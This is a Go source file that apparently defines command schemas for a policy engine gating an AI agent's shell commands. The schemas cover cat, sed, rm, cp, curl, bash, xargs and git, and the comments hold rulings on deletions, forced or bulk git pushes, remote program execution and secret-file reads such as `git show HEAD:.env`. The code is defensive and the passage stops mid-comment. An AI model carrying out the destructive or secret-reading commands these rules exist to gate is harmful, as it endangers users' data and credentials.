package cmddesc

import "sort"

// Registry maps a command basename to its schema value. It is the ONLY place
// a command name appears in the spike: adding a command is adding an entry.
type Registry struct {
	schemas map[string]CommandSchema
}

// NewRegistry builds a registry from schema values, keyed by Name.
func NewRegistry(schemas ...CommandSchema) Registry {
	r := Registry{schemas: make(map[string]CommandSchema, len(schemas))}
	for _, s := range schemas {
		r.schemas[s.Name] = s
	}
	return r
}

// Lookup returns the schema for a basename.
func (r Registry) Lookup(basename string) (CommandSchema, bool) {
	s, ok := r.schemas[basename]
	return s, ok
}

// Names lists the registered basenames, sorted.
func (r Registry) Names() []string {
	names := make([]string, 0, len(r.schemas))
	for n := range r.schemas {
		names = append(names, n)
	}
	sort.Strings(names)
	return names
}

// DefaultRegistry returns the spike's registry as plain values. head, rm and
// tee are the proof that another command is ONLY a registry entry; sh is the
// proof that a second NAME for the same semantics is only a second key.
func DefaultRegistry() Registry {
	all := append(coreSchemas(), pluginToolSchemas()...)
	for _, more := range [][]CommandSchema{
		repoBaseToolSchemas(), pbToolSchemas(), pgDiskReclaimerToolSchemas(), pluginProbeSchemas(), workplaceToolSchemas(),
		safecmdsNoSpecSchemas(), dangerousCmdsSchemas(), buildtoolsSchemas(), gradleCargoSchemas(), yathPrefetchSchemas(), infraSchemas(), macosProbeSchemas(),
		hostprobeToolSchemas(),
	} {
		all = append(all, more...)
	}
	return NewRegistry(all...)
}

// coreSchemas is the registry as it stood before pg2-cjfpy.2/.3; the plugin-
// instructed CLIs (registry_plugin_tools.go, registry_repo_base.go) are
// appended in DefaultRegistry.
func coreSchemas() []CommandSchema {
	return []CommandSchema{
		catSchema, headSchema, sedSchema, rmSchema, cpSchema, teeSchema,
		bashSchema, renamed(bashSchema, "sh"),
		xargsSchema, curlSchema,
		gitSchema,
		echoSchema, printfSchema, trueSchema, falseSchema, testSchema, renamed(testSchema, "["),
		// pg2-dbrsg: the shell builtins skills' control-flow statements use.
		pwdSchema, readSchema, shiftSchema, exitSchema,
		lsSchema, wcSchema, sortSchema, tailSchema, grepSchema, mkdirSchema,
		exportSchema,
		// assume and the source/. builtins that run it: an agent never assumes a role.
		assumeSchema, sourceSchema, renamed(sourceSchema, "."),
		// slice 3n (registry_breadth.go): beads, trivial inert commands,
		// JSON/YAML processors, gofmt.
		bdSchema, sleepSchema, whichSchema, pgrepSchema, psSchema,
		jqSchema, yqSchema, gofmtSchema,
		// slice 3o: cd (graph-level CWD threading in effectgraph).
		cdSchema,
		// slice 3p: awk/gawk dialect classifier and schema.
		awkSchema, renamed(awkSchema, "gawk"),
		// slice 3q: find interpreter (starting points, expression walk,
		// -delete/-exec/-fprint).
		findSchema,
		// slice 3x: go subcommand schema (test/generate/run/build/vet/fmt/
		// list/env/version/mod/clean/install/get) and TrustedCheckoutExec.
		goSchema,
		// slice 3y: kubectl subcommand schema and the per-kube-context
		// operator policy (KubeContextPolicy).
		kubectlSchema,
		// slice 3aa: ssh's own EffectNet-plus-remote-scoped-child schema.
		sshSchema,
		// slice 3ad: scp's own bespoke per-operand local/remote dispatch —
		// see scpSchema/scpInterpreter's doc comments (interpreter_scp.go).
		scpSchema,
		// slice 3ah (tc-8og1 item 3 sub-slice 2): treefmt, the formatter
		// multiplexer — see treefmtSchema's own doc comment.
		treefmtSchema,
		// slice 3aj (tc-8og1 item 3 sub-slice 4): the build-tool family's
		// verb-dispatch wrappers — see registry_breadth.go's
		// justSchema/npmSchema/devboxSchema doc comments.
		justSchema, npmSchema, devboxSchema,
		// slice 3ak (tc-8og1 item 3 sub-slice 5, final): nix run's
		// installable-reference verb-dispatch shape — see
		// registry_breadth.go's nixSchema/nixRunSchema doc comments.
		nixSchema,
		// Phase 2 packet tc-o14i5.3.11 (design item j): rtk's own
		// passthrough registration — see registry_breadth.go's rtkSchema
		// doc comment.
		rtkSchema,
		// Phase 2 packet tc-o14i5.3.5: sqlite3 (-init config source, -cmd exec
		// program) - see registry_execsource.go.
		sqlite3Schema,
	}
}

// renamed returns a copy of s registered under another basename. The Flags
// map is shared, which is fine: schemas are read-only values.
func renamed(s CommandSchema, name string) CommandSchema {
	s.Name = name
	return s
}

// Schema-author shorthands for the common flag shapes.
var (
	// inert is the arity-0, transform-free flag spec.
	inert = FlagSpec{}
	// literal1 takes one inert value.
	literal1 = FlagSpec{Arity: ArityOne, Operand: Literal}
	// literalOpt takes an inert value only when glued (`--backup[=CONTROL]`).
	literalOpt = FlagSpec{Arity: ArityOptionalGlued, Operand: Literal}
)

var catSchema = CommandSchema{
	Name:       "cat",
	Provenance: "GNU coreutils 9.x cat --help",
	Flags: map[string]FlagSpec{
		"-n": inert, "--number": inert,
		"-b": inert, "--number-nonblank": inert,
		"-A": inert, "--show-all": inert,
		"-E": inert, "--show-ends": inert,
		"-T": inert, "--show-tabs": inert,
		"-s": inert, "--squeeze-blank": inert,
		"-v": inert, "--show-nonprinting": inert,
		"-e": inert, "-t": inert, "-u": inert,
	},
	Positionals:  PositionalSpec{Rest: PathRead, StdinToken: "-"},
	Stdin:        StdinWhenNoPathOperands,
	Stdout:       StdoutContent,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

var headSchema = CommandSchema{
	Name:       "head",
	Provenance: "GNU coreutils 9.x head --help",
	Flags: map[string]FlagSpec{
		"-n": {Arity: 1, Operand: Literal}, "--lines": {Arity: 1, Operand: Literal},
		"-c": {Arity: 1, Operand: Literal}, "--bytes": {Arity: 1, Operand: Literal},
		"-q": inert, "--quiet": inert,
		"-v": inert, "--verbose": inert,
	},
	Positionals: PositionalSpec{Rest: PathRead, StdinToken: "-"},
	Stdin:       StdinWhenNoPathOperands,
	Stdout:      StdoutContent,
	UnknownFlag: UnknownFlagInsufficient,
	// tc-kf5m0: the obsolete `head -NUM` count spelling.
	NumericCount: true,
	EndOfOptions: true,
}

// sedSchema: the first positional is the program unless -e/-f supplied one;
// the rest are input files, which -i upgrades from read to modify. sed has no
// `-` stdin token (a file named `-` is a file), so stdin is the
// no-path-operands rule alone.
//
// Abbreviated long options: GNU sed parses with getopt_long, which accepts a
// unique prefix (`--qui` is --quiet, `--in-pl=.b` is --in-place and edits the
// file; `--s` is ambiguous among --silent, --separate and --sandbox). The
// decision is to ENABLE LongOptionPrefix so an abbreviated read-only form is
// judged like its full spelling and an abbreviated in-place form is still a
// modify, never a read. UnmodeledLongFlags carries the long options sed has
// that this schema does not model (--help, --version, --file) so an ambiguity or a
// resolution to them stays unknown, as in sed. Short options cluster as in
// getopt: `-ni` is -n then -i, `-in` is -i with the glued suffix "n", `-Ei`
// is -E then -i.
var sedSchema = CommandSchema{
	Name:       "sed",
	Provenance: "sed (GNU sed) 4.10, sed --help",
	Flags: map[string]FlagSpec{
		"-n": inert, "--quiet": inert, "--silent": inert,
		"-E": inert, "-r": inert, "--regexp-extended": inert,
		"-s": inert, "--separate": inert,
		"-z": inert, "--null-data": inert,
		"-u": inert, "--unbuffered": inert,
		"--posix": inert, "--debug": inert, "--sandbox": inert,
		"--follow-symlinks": inert,
		"-e":                {Arity: ArityOne, Operand: Program("sed")}, "--expression": {Arity: ArityOne, Operand: Program("sed")},
		"-i":         {Arity: ArityOptionalGlued, Operand: Literal, Transform: EffectTransform{Kind: TransformInPlace}},
		"--in-place": {Arity: ArityOptionalGlued, Operand: Literal, Transform: EffectTransform{Kind: TransformInPlace}},
		"-l":         literal1, "--line-length": literal1,
	},
	Positionals: PositionalSpec{
		Leading:               []OperandRole{Program("sed")},
		LeadingSkippedByFlags: []string{"-e", "--expression", "-f", "--file"},
		Rest:                  PathRead,
	},
	Stdin:              StdinWhenNoPathOperands,
	Stdout:             StdoutContent,
	UnknownFlag:        UnknownFlagInsufficient,
	EndOfOptions:       true,
	LongOptionPrefix:   true,
	UnmodeledLongFlags: []string{"--help", "--version", "--file"},
}

// rmSchema: every positional is deleted. `--preserve-root[=all]` is
// optional-glued per --help (its value is inert either way).
var rmSchema = CommandSchema{
	Name:       "rm",
	Provenance: "rm (GNU coreutils) 9.11, rm --help",
	Flags: map[string]FlagSpec{
		"-f": inert, "--force": inert,
		"-i": inert, "-I": inert,
		"--interactive": literalOpt,
		"-r":            inert, "-R": inert, "--recursive": inert,
		"-d": inert, "--dir": inert,
		"-v": inert, "--verbose": inert,
		"--one-file-system":  inert,
		"--preserve-root":    literalOpt,
		"--no-preserve-root": inert,
	},
	Positionals:  PositionalSpec{Rest: PathDelete},
	Stdin:        StdinNever,
	Stdout:       StdoutNone,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// cpSchema: sources are read and the LAST positional is the destination
// (truncated, or created under -n) unless -t named a target directory, in
// which case that directory is modified. At least one source is required.
// Flags on this host's --help that change WHAT is written (-l/-s link instead
// of copy, -b and --backup+-S naming a backup file, --remove-destination,
// --attributes-only, --reflink, --sparse, -d, -Z, --context, --copy-contents,
// --keep-directory-symlink, --strip-trailing-slashes, --no-preserve, --debug)
// are left unmodeled beyond what the brief named, so they abstain.
var cpSchema = CommandSchema{
	Name:       "cp",
	Provenance: "cp (GNU coreutils) 9.11, cp --help",
	Flags: map[string]FlagSpec{
		"-r": inert, "-R": inert, "--recursive": inert,
		"-a": inert, "--archive": inert,
		"-p": inert,
		"-v": inert, "--verbose": inert,
		"-f": inert, "--force": inert,
		"-i": inert, "--interactive": inert,
		"-u": inert,
		"-L": inert, "--dereference": inert,
		"-P": inert, "--no-dereference": inert,
		"-H":        inert,
		"-x":        inert,
		"--parents": inert,
		"-n":        {Transform: EffectTransform{Kind: TransformNoClobber}}, "--no-clobber": {Transform: EffectTransform{Kind: TransformNoClobber}},
		"-t": {Arity: ArityOne, Operand: PathModify}, "--target-directory": {Arity: ArityOne, Operand: PathModify},
		"-T": inert, "--no-target-directory": inert,
		"-S": literal1, "--suffix": literal1,
		"--backup":   literalOpt,
		"--preserve": literalOpt,
		"--update":   literalOpt,
	},
	Positionals: PositionalSpec{
		Rest:                   PathRead,
		MinRest:                1,
		Trailing:               []OperandRole{PathTruncate},
		TrailingSkippedByFlags: []string{"-t", "--target-directory"},
	},
	Stdin:        StdinNever,
	Stdout:       StdoutNone,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// teeSchema: stdin is copied to stdout and to every file operand, which is
// truncated — or appended to (modify) under -a.
var teeSchema = CommandSchema{
	Name:       "tee",
	Provenance: "tee (GNU coreutils) 9.11, tee --help",
	Flags: map[string]FlagSpec{
		"-a": {Transform: EffectTransform{Kind: TransformAppend}}, "--append": {Transform: EffectTransform{Kind: TransformAppend}},
		"-i": inert, "--ignore-interrupts": inert,
		"-p":             inert,
		"--output-error": literalOpt,
	},
	Positionals:  PositionalSpec{Rest: PathTruncate},
	Stdin:        StdinAlways,
	Stdout:       StdoutContent,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// bashSchema (also registered as sh): `-c` carries a shell program that the
// shell dialect hands back for recursion; the positionals after it are $0,
// $1... (inert). WITHOUT `-c` the first positional is a SCRIPT FILE that will
// be executed — role Program("shell-file"), a dialect with no interpreter, so
// it is insufficient: we cannot read the file, and Abstain is the honest
// answer. Options end at the first positional (a later `-x` belongs to the
// script). Stdin is StdinNever for the modeled forms; the no-`-c`, no-file
// form reads a script from stdin, which resolveRoles already makes
// insufficient (too few positionals) — an accepted gap, not a modeled stdin
// read. `-n` (noexec; `help set`: "-n  Read commands but do not execute them")
// only parses, so the script operand is read, not run: LeadingSkippedByFlags
// drops the shell-file program slot and RestOverride makes every positional a
// PathRead (a secret-named script is judged like `cat`, since the parser's
// syntax errors quote its lines). With `-c` the program text is still
// interpreted and recursed on. `+O` is listed
// for completeness but the generic scanner only recognises `-`-prefixed
// tokens, so it currently lands as a positional (inert under -c; the
// script-file slot otherwise — insufficient either way).
var bashSchema = CommandSchema{
	Name:       "bash",
	Provenance: "GNU bash 5.3.9, bash --help / help set",
	Flags: map[string]FlagSpec{
		"-c": {Arity: ArityOne, Operand: Program("shell")},
		"-x": inert, "-e": inert, "-u": inert, "-v": inert,
		"-n": inert,
		"-l": inert, "--login": inert,
		"-i":          inert,
		"--norc":      inert,
		"--noprofile": inert,
		"--posix":     inert,
		"-o":          literal1,
		"-O":          literal1, "+O": literal1,
	},
	Positionals: PositionalSpec{
		Leading:               []OperandRole{Program("shell-file")},
		LeadingSkippedByFlags: []string{"-c", "-n"},
		Rest:                  Literal,
		RestOverride:          RestOverride{Flags: []string{"-n"}, Role: PathRead},
	},
	Stdin:                 StdinNever,
	Stdout:                StdoutNone,
	UnknownFlag:           UnknownFlagInsufficient,
	EndOfOptions:          true,
	PositionalsEndOptions: true,
}

// xargsSchema: the positionals are the argv of the command xargs runs, which
// only the xargs interpreter can give meaning to (Rest is Literal for the
// generic layer). Options end at the first positional (GNU getopt `+`: a
// later `-f` belongs to the child). Stdin is Always even under `-a FILE`,
// which actually replaces it — an over-report in the fail-closed direction.
// `-p`/`--interactive` and `--process-slot-var` are left out (abstain). Host
// spellings differ from the brief: `-E END` is short-only and `-e`/`--eof`
// take an OPTIONAL glued value.
var xargsSchema = CommandSchema{
	Name:        "xargs",
	Provenance:  "xargs (GNU findutils) 4.10.0, xargs --help",
	Interpreter: "xargs",
	Flags: map[string]FlagSpec{
		"-0": inert, "--null": inert,
		"-r": inert, "--no-run-if-empty": inert,
		"-t": inert, "--verbose": inert,
		"-x": inert, "--exit": inert,
		"-o": inert, "--open-tty": inert,
		"-n": literal1, "--max-args": literal1,
		"-L": literal1, "--max-lines": literal1,
		"-l": literalOpt,
		"-P": literal1, "--max-procs": literal1,
		"-s": literal1, "--max-chars": literal1,
		"-d": literal1, "--delimiter": literal1,
		"-E": literal1,
		"-e": literalOpt, "--eof": literalOpt,
		"-I": literal1,
		"-i": literalOpt, "--replace": literalOpt,
		"-a": {Arity: ArityOne, Operand: PathRead}, "--arg-file": {Arity: ArityOne, Operand: PathRead},
	},
	Positionals:           PositionalSpec{Rest: Literal},
	Stdin:                 StdinAlways,
	Stdout:                StdoutNone,
	UnknownFlag:           UnknownFlagInsufficient,
	EndOfOptions:          true,
	PositionalsEndOptions: true,
}

// curlSchema: URLs are positionals (or --url values) that the curl
// interpreter turns into net effects; the data flags use the generic
// data-or-@file convention; -o truncates, -T reads. Deliberately left out so
// they abstain: -k/--insecure, -u/--user, -O/--remote-name, -b/-c cookies,
// -x/--proxy, and -H's own `@file` form (modeled as a literal). -K/--config
// is a config-source operand (packet tc-o14i5.3.5).
// `--include` is the pre-8.10 spelling of `--show-headers`; this host still
// accepts it.
var curlSchema = CommandSchema{
	Name:        "curl",
	Provenance:  "curl 8.21.0, curl --help all",
	Interpreter: "curl",
	Flags: map[string]FlagSpec{
		"-s": inert, "--silent": inert,
		"-S": inert, "--show-error": inert,
		"-L": inert, "--location": inert,
		"-f": inert, "--fail": inert,
		"-i": inert, "--include": inert, "--show-headers": inert,
		"-I": inert, "--head": inert,
		"-v": inert, "--verbose": inert,
		"-G": inert, "--get": inert,
		"--compressed": inert,
		"-N":           inert, "--no-buffer": inert,
		"-o": {Arity: ArityOne, Operand: PathTruncate}, "--output": {Arity: ArityOne, Operand: PathTruncate},
		"-H": literal1, "--header": literal1,
		"-A": literal1, "--user-agent": literal1,
		"-X": literal1, "--request": literal1,
		"-m": literal1, "--max-time": literal1,
		"--connect-timeout": literal1,
		"--retry":           literal1,
		"-w":                literal1, "--write-out": literal1,
		"-d": {Arity: ArityOne, Operand: DataOrAtFile}, "--data": {Arity: ArityOne, Operand: DataOrAtFile},
		"--data-binary":    {Arity: ArityOne, Operand: DataOrAtFile},
		"--data-raw":       {Arity: ArityOne, Operand: DataOrAtFile},
		"--data-urlencode": {Arity: ArityOne, Operand: DataOrAtFile},
		"-F":               {Arity: ArityOne, Operand: DataOrAtFile}, "--form": {Arity: ArityOne, Operand: DataOrAtFile},
		"-T": {Arity: ArityOne, Operand: PathRead}, "--upload-file": {Arity: ArityOne, Operand: PathRead},
		"--url": literal1,
		// -K/--config: curl.1 "Specify a text file to read curl arguments from"; the
		// file can carry any option (url, output, proxy, ...), so it is a config source.
		"-K": {Arity: ArityOne, Operand: ConfigSource}, "--config": {Arity: ArityOne, Operand: ConfigSource},
	},
	Positionals:  PositionalSpec{Rest: Literal},
	Stdin:        StdinNever,
	Stdout:       StdoutContent,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: false,
}

// gitSchema: subcommand dispatch (CommandSchema.Subcommands). Flags is the
// GLOBAL-option table, scanned by interpretSubcommand until the first
// positional (the subcommand key); Positionals/Stdin/Stdout/ImplicitEffects
// on THIS value are unused. Modeled inert (they cannot change what a
// subcommand sees or does): --no-pager/-P, --paginate/-p (pager selection),
// --no-optional-locks, --literal-pathspecs/--glob-pathspecs/
// --noglob-pathspecs/--icase-pathspecs (pathspec magic — the subcommand's own
// pathspec text is unaffected either way, only how *later* magic characters
// in it are interpreted, which this slice does not model any command
// consuming), --no-replace-objects. Deliberately LEFT UNMODELED (abstain),
// because each changes WHERE or HOW the subcommand acts: `-C <dir>` and
// `--work-tree=`/`--git-dir=` change the working tree/repo location a
// pathspec resolves against, `-c <k=v>` and `--config-env=` can override any
// config the subcommand consults (including remote URLs), `--exec-path=`
// changes which git-* helper binaries run, `--namespace=` changes which refs
// a ref name resolves to, and `--super-prefix=` (an internal, undocumented
// flag on this host — still excluded on the same rationale) changes the
// effective path prefix for submodule recursion. `--bare` is also left
// unmodeled per the brief.
var gitSchema = CommandSchema{
	Name:       "git",
	Provenance: "git version 2.54.0, git --help / git help git",
	Flags: map[string]FlagSpec{
		"--no-pager": inert, "-P": inert,
		"--paginate": inert, "-p": inert,
		"--no-optional-locks":  inert,
		"--literal-pathspecs":  inert,
		"--glob-pathspecs":     inert,
		"--noglob-pathspecs":   inert,
		"--icase-pathspecs":    inert,
		"--no-replace-objects": inert,
		// pg2-7z71z: `git --help` / `git --version` (usage / version text on
		// stdout; verified on git 2.54.0). Only the bare help-only form is
		// special-cased (interpretSubcommand's helpOnlyInvocation); `-h` and `-v`
		// stay unmodeled.
		"--help": inert, "--version": inert,
		// pg2-cjfpy.2: the two global options the integrate-branch and
		// session-wrapup skills pass. -C is the per-command working-directory
		// role (the command's relative paths re-base against it); -c is
		// judged per key by the P16 table (packet tc-o14i5.3.5; see
		// registry_git_ext.go).
		"-C":           {Arity: ArityOne, Operand: CommandDir},
		"-c":           gitConfigPairFlag,
		"--config-env": gitConfigEnvFlag,
		"--exec-path":  {Arity: ArityOptionalGlued, Operand: ExecPath},
	},
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
	Subcommands: withGitExtensions(map[string]CommandSchema{
		"status":    gitStatusSchema,
		"clean":     gitCleanSchema,
		"push":      gitPushSchema,
		"log":       gitLogSchema,
		"show":      gitShowSchema,
		"diff":      gitDiffSchema,
		"rev-parse": gitRevParseSchema,
		"rev-list":  gitRevListSchema,
		"branch":    gitBranchSchema,
		"reset":     gitResetSchema,
		"worktree":  gitWorktreeSchema,
		"config":    gitConfigSchema,
		"add":       gitAddSchema,
		"commit":    gitCommitSchema,
		"rm":        gitRmSchema,
		"mv":        gitMvSchema,
	}),
}

// gitStatusSchema: an implicit PathRead of "." ALWAYS fires (git status
// always reports on the working tree even with no pathspec); each pathspec
// positional is an additional PathRead. Flags verified against this host's
// `git status -h`; every modeled spelling is inert (output formatting only).
var gitStatusSchema = CommandSchema{
	Name:       "status",
	Provenance: "git version 2.54.0, git status -h",
	Flags: map[string]FlagSpec{
		"-s": inert, "--short": inert,
		"--long": inert,
		"-b":     inert, "--branch": inert,
		"--show-stash": inert,
		"--porcelain":  literalOpt,
		"-z":           inert,
		"-v":           inert, "--verbose": inert,
		"-u": literalOpt, "--untracked-files": literalOpt,
		"--ignored":      literalOpt,
		"--ahead-behind": inert, "--no-ahead-behind": inert,
		"--renames": inert, "--no-renames": inert,
		"--column": literalOpt, "--no-column": inert,
		"--no-lock-index":     inert,
		"--ignore-submodules": literalOpt,
	},
	Positionals: PositionalSpec{Rest: PathRead},
	ImplicitEffects: []ImplicitEffect{
		{Role: PathRead, Target: "."},
	},
	Stdin:        StdinNever,
	Stdout:       StdoutMetadata,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// gitCleanSchema: every pathspec is a PathDelete, and an implicit PathDelete
// of "." fires when NO pathspec is given.
//
// `-n`/`--dry-run` are DELIBERATELY ABSENT from Flags, so they are unknown
// flags => insufficient => Abstain. Operator ruling pg2-4yy4r item 3
// (2026-07-30, implemented in production by pg2-u0e0c; reaffirmed on
// tc-z806.4, 2026-09-07): `git clean` abstains in EVERY spelling, dry-run
// included, with no flag inspection — the flag-aware split (approve
// -n/--dry-run, abstain -f) was refuted because the flag test itself is the
// bug surface (`-fdx` is one token; git accepts any unambiguous long-option
// prefix). Slice 3a had modeled -n/--dry-run as a real TransformDryRun here,
// which auto-approved `git clean -n`; that re-litigated the ruling and is
// undone as data. TransformDryRun itself is unaffected (git push -n is a
// separate pending decision, tc-ife3 item 2). Raising clean to Reject would
// need a NEW ruling (production's clean arm asks for one).
//
// `-i`/`--interactive` is likewise left unmodeled (its prompts make the
// actual deletions data-dependent, not statically knowable). Flags verified
// against this host's `git clean -h`.
var gitCleanSchema = CommandSchema{
	Name:       "clean",
	Provenance: "git version 2.54.0, git clean -h",
	Flags: map[string]FlagSpec{
		"-f": inert, "--force": inert,
		"-d": inert,
		"-x": inert, "-X": inert,
		"-q": inert, "--quiet": inert,
		"-e": literal1, "--exclude": literal1,
	},
	Positionals: PositionalSpec{Rest: PathDelete},
	ImplicitEffects: []ImplicitEffect{
		{Role: PathDelete, Target: ".", WhenNoPositionals: true},
	},
	Stdin: StdinNever,
	// clean always explains what it removed (or would remove, under -n) —
	// filenames only, so metadata rather than content.
	Stdout:       StdoutMetadata,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
}

// gitPushSchema: the leading positional (when any positional is given at
// all — LeadingOptional) names the remote, a KindRemote operand whose default
// Operation is "push"; -f/--force upgrade that to "force-push" and -d/--delete
// to "delete-ref" (TransformForce/TransformDeleteRef, applied generically by
// effect shape); a BARE --force-with-lease marks it "push-lease"
// (TransformForceWithLease); -n/--dry-run MARKS it via TransformDryRun
// (cmddesc/transform.go) rather than removing it — slice 3w (tc-lc8f item
// 4d; tc-ife3 item 2): a dry run of an ordinary push still nets Approve
// (effectpolicy's RemoteMutation treats a DryRun-marked "push" as
// Permitted), but a dry run of what would otherwise be a FORBIDDEN operation
// (force-push, delete-ref) abstains instead of silently auto-approving, per
// an operator ruling recorded on RemoteMutation and TransformDryRun's own
// doc comments — this holds regardless of whether -n or the force/delete flag
// appears first on the command line. With NO positional at all, an implicit
// effect stands in for the default remote, marked Dynamic because which
// remote that is comes from git config at runtime, not from argv.
//
// pg2-cjfpy.2 (R6, ADR 0075: "git push and --force-with-lease approvable;
// plain --force REJECT; --mirror and --prune REJECT"): the plugin skills
// instruct `git push -u <remote> <branch>` and `git push --force-with-lease
// -u <remote> <branch>` (integrate-branch:pull-request), so the plain forms
// are now Permitted by RemoteMutation — but ONLY for the shapes the old
// engine's incident history (pg2-abb65, pg2-bohpm) showed are the real
// holes, each closed here in DATA:
//   - the remote must be a plain configured remote NAME (policy: a URL or
//     path remote is Unknown — repository contents would leave to an
//     arbitrary host);
//   - the refspec positionals are GitRefspec-gated (packet tc-o14i5.3.10): a
//     `+src:dst` (force) refspec or one with a glob is insufficient; a `:dst`
//     (delete) refspec, like --delete, retargets the push to "delete-ref" and
//     records the deleted refs on the effect (Effect.DelRefs) so the policy can
//     reject deleting the primary branch or a tag and abstain on any other;
//   - --force-with-lease takes NO glued value: `--force-with-lease=<ref>`
//     (cross-branch lease) is an error → insufficient;
//   - --prune/--mirror push or delete MORE than the named refs: retargeted to
//     the Forbidden "push-bulk" operation (R6 rejects --mirror and --prune);
//   - --all/--branches/--tags push more than the named refs WITHOUT rewriting
//     or deleting any: retargeted to "push-multiref", judged like an ordinary
//     push (packet tc-o14i5.3.10; a force/delete on the same line still wins);
//   - --receive-pack/--exec (a program run on the remote side — or locally
//     for a path remote) are modeled as the exec-program effect kind
//     (ExecRemote, Detail RemoteProgramDetail), which ConfigExecSourcePolicy
//     rejects. Source: git 2.54.0 `git help push`: "--receive-pack=<git-
//     receive-pack>, --exec=<git-receive-pack>: Path to the git-receive-pack
//     program on the remote end".
//
// Deliberately left unmodeled (abstain): --no-verify (skips the pre-push
// hook — a materially different trust boundary), --signed[=] (changes what
// the push cryptographically asserts), --recurse-submodules (recurses into
// repositories this schema knows nothing about), --repo, --force-if-includes.
// Flags verified against this host's `git push -h`.
var gitPushSchema = CommandSchema{
	Name:       "push",
	Provenance: "git version 2.54.0, git push -h",
	Flags: map[string]FlagSpec{
		"-n": {Transform: EffectTransform{Kind: TransformDryRun}}, "--dry-run": {Transform: EffectTransform{Kind: TransformDryRun}},
		"-f": {Transform: EffectTransform{Kind: TransformForce}}, "--force": {Transform: EffectTransform{Kind: TransformForce}},
		"--force-with-lease": {Transform: EffectTransform{Kind: TransformForceWithLease}},
		"-d":                 {Transform: EffectTransform{Kind: TransformDeleteRef}}, "--delete": {Transform: EffectTransform{Kind: TransformDeleteRef}},
		"-v": inert, "--verbose": inert,
		"-q": inert, "--quiet": inert,
		"--porcelain": inert,
		"--progress":  inert, "--no-progress": inert,
		"-u": inert, "--set-upstream": inert,
		"--follow-tags": inert,
		"--tags":        pushMultiRef, "--all": pushMultiRef, "--branches": pushMultiRef,
		"--prune": pushBulk, "--mirror": pushBulk,
		"--receive-pack": {Arity: ArityOne, Operand: ExecRemote}, "--exec": {Arity: ArityOne, Operand: ExecRemote},
		"--atomic": inert, "--no-atomic": inert,
		"--thin": inert, "--no-thin": inert,
		"-o": literal1, "--push-option": literal1,
	},
	Positionals: PositionalSpec{
		Leading:         []OperandRole{Remote("push")},
		LeadingOptional: true,
		Rest:            GitRefspec("push"),
	},
	ImplicitEffects: []ImplicitEffect{
		{Role: Remote("push"), Target: "<default-remote>", Dynamic: true, WhenNoPositionals: true},
	},
	Stdin:        StdinNever,
	Stdout:       StdoutNone,
	UnknownFlag:  UnknownFlagInsufficient,
	EndOfOptions: true,
	// gitcli(7) "Abbreviating long options": `--m` is --mirror, `--del` is
	// --delete, `--force-w` is --force-with-lease. UnmodeledLongFlags is the
	// rest of git 2.54.0's `git push -h` long options so an ambiguous prefix
	// (`--f`, `--d`, `--force-`) stays unknown, as it is in git.
	LongOptionPrefix: true,
	UnmodeledLongFlags: []string{
		"--repo", "--force-if-includes", "--recurse-submodules", "--signed",
		"--verify", "--no-verify", "--ipv4", "--ipv6",
		"--no-repo", "--no-all", "--no-branches", "--no-mirror", "--no-delete",
		"--no-tags", "--no-dry-run", "--no-porcelain", "--no-force",
		"--no-force-with-lease", "--no-force-if-includes",
		"--no-recurse-submodules", "--no-receive-pack", "--no-exec",
		"--no-set-upstream", "--no-prune", "--no-follow-tags", "--no-signed",
		"--no-push-option", "--no-verbose", "--no-quiet",
	},
}

// pushBulk is the flag shape for git push options that push or delete more
// than the refs the command line names: it retargets BOTH push spellings to
// the Forbidden "push-bulk" operation.
var pushBulk = FlagSpec{Transform: EffectTransform{Kind: TransformRetargetRemote, From: "push,push-lease,push-multiref,delete-ref", To: "push-bulk"}}

// pushMultiRef is the flag shape for git push options that push MORE THAN the
// named refs without rewriting or deleting any (--all, --branches, --tags):
// the "push-multiref" Operation, judged like an ordinary push (every ref a
// non-forced push updates must fast-forward; server-side protection is the
// backstop, R6). A plain --force / --delete seen on the same command still
// wins (TransformForce / TransformDeleteRef retarget it).
var pushMultiRef = FlagSpec{Transform: EffectTransform{Kind: TransformRetargetRemote, From: "push,push-lease", To: "push-multiref"}}

// gitLogSchema, gitShowSchema, gitDiffSchema, gitRevParseSchema,
// gitRevListSchema: read-only history/plumbing queries, verified against
// this host's git 2.54.0 (`git help log`/`show`/`diff`/`rev-parse`/
// `rev-list`, man pages — `-h` alone only prints an abbreviated subset for
// this family, so `git help <sub>` was used to confirm every flag below).
//
// Positionals are revisions, revision-ranges and pathspecs, modeled GitPathspec:
// a pathspec or a `REV:PATH` blob name is read as the plain path it names so
// the secret-path policy sees it (`git show HEAD:.env`, `git log -p -- .env`),
// a pathspec exclusion and a bare revision name no path. Whether a REVISION
// touches a secret file (`git diff HEAD~1`, `git log -p`) cannot be judged by
// name and is left as before. log/rev-parse/rev-list get an ALWAYS-on implicit
// PathRead of ".git" (metadata — which refs/objects exist); show/diff get an
// implicit PathRead of "." (content may flow through the diff/show output)
// plus StdoutContent.
var gitLogSchema = CommandSchema{
	Name:       "log",
	Provenance: "git version 2.54.0, git help log",
	Flags: map[string]FlagSpec{
		"--oneline": inert,
		"-n":        literal1, "--max-count": literal1,
		"--stat":      inert,
		"-p":          inert,
		"--name-only": inert, "--name-status": inert,
		"--format": literal1, "--pretty": literal1,
		"--since": literal1, "--after": literal1,
		"--until": literal1, "--before": literal1,
		"--author": literal1,
		"--grep":   literal1,
		"-S":       literal1, "-G": literal1,
		"--output": {Arity: ArityOne, Operand: PathTruncate},
		// Output-selection options from `git help log` (OPTIONS and the diff-options
		// block it includes): none reads a file or runs a helper.
		"--no-ext-diff": inert, "--no-color": inert, "--no-decorate": inert,
		"--decorate": literalOpt, "--date": literal1,
		"-i": inert, "--regexp-ignore-case": inert, "--follow": inert,
	},
	Positionals: PositionalSpec{Rest: GitPathspec},
	ImplicitEffects: []ImplicitEffect{
		{Role: PathRead, Target: ".git"},
	},
	Stdin:       StdinNever,
	Stdout:      StdoutMetadata,
	UnknownFlag: UnknownFlagInsufficient,
	// `git log -5` is the documented "-<number>" spelling of --max-count
	// (git help log, "Commit Limiting": "-<number>, -n <number>,
